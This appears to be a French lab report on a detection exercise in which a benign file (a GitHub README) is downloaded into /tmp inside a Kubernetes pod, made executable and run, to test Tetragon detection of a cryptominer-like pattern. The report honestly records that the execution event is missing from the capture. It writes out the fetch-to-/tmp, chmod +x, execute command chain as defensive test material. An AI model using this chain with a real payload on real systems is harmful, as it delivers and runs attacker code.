# Scénario 4 : téléchargement et exécution d'un binaire depuis /tmp

- **Responsable** : Binta (E2)
- **Relecteur** : Habib (E3)
- **Référence MITRE ATT&CK** : [T1105, transfert d’outil](https://attack.mitre.org/techniques/T1105/) par analogie. [T1496, détournement de ressources](https://attack.mitre.org/techniques/T1496/), reste une hypothèse sans preuve dans cette trace.
- **Cible** : pod `vuln-app`, namespace `demo`

## Objectif
Simuler le schéma classique d'un cryptominer : un attaquant télécharge un binaire dans un dossier accessible en écriture, le rend exécutable, puis le lance. Le fichier téléchargé est un simple texte inoffensif (README de kind), substitut sans danger d'un binaire malveillant.

## Commandes exécutées
~~~bash
kubectl exec -it -n demo deploy/vuln-app -- /bin/bash
python3 -c "import urllib.request; urllib.request.urlretrieve('https://raw.githubusercontent.com/kubernetes-sigs/kind/main/README.md', '/tmp/payload')"
chmod +x /tmp/payload
ls -la /tmp/payload
/tmp/payload
exit
~~~

Remarque : `curl` et `wget` ne sont pas installés dans l'image (`python:3.12-slim`), d'où l'usage de Python pour le téléchargement.

## Appels système attendus
- `execve` : `python3`, `chmod`, `ls`, puis la tentative d'exécution de `/tmp/payload`.
- `openat`/`write` lors du téléchargement (non visibles avec la configuration par défaut de Tetragon).

## Résultat attendu (Tetragon)
Une chaîne de processus : téléchargement vers `/tmp`, `chmod +x` sur ce même chemin, puis tentative d'exécution directe depuis `/tmp`.

## Résultat observé
Capture complète : `preuves/s4-events.txt`.
- `/usr/local/bin/python3 -c "..."` : l'URL complète et le chemin `/tmp/payload` sont visibles en argument.
- `/usr/bin/chmod "+x /tmp/payload"` : le chemin cible est en clair.
- `/usr/bin/ls "-la /tmp/payload"` se termine avec le code 0. La sortie de la commande et les permissions effectives ne figurent pas dans cette capture.
- Les deux lignes de sortie de code 2 concernent `/bin/bash`. La tentative décrite dans le protocole n’est pas confirmée par un événement d’exécution de `/tmp/payload`. La capture ne suffit donc pas à établir le motif complet.

### Relecture E3

Les [événements d’origine](preuves/s4-events.txt) restent inchangés. Ils montrent les arguments de Python et de chmod ainsi que leurs sorties avec le code 0. Pour vérifier séparément la détection sous `/tmp`, le [test défensif E3](../../benchmarks/e3/detection.py) utilise une copie locale du programme inoffensif `true`. Ce test indépendant ne reconstitue pas les événements manquants de la session initiale.

## Remarques
- La combinaison **téléchargement vers /tmp → chmod +x → exécution depuis /tmp** est un motif très reconnaissable, rarement légitime : bon candidat pour une règle simple et peu bruyante.
- Ici le téléchargement passe par Python (bibliothèque `urllib`), pas par un outil réseau dédié : une règle qui ne surveillerait que `curl`/`wget` manquerait ce cas. Il vaut mieux cibler l'écriture puis l'exécution dans `/tmp`, indépendamment de l'outil de téléchargement.
- Faux positif possible : certains outils légitimes (installateurs, outils de CI) écrivent et exécutent aussi depuis `/tmp`. À affiner avec le contexte (image, namespace) aux semaines 4-5.
- Le fichier téléchargé est un texte inoffensif, jamais un binaire ni un script réellement exécutable : aucune charge malveillante n'a été utilisée dans ce lab.
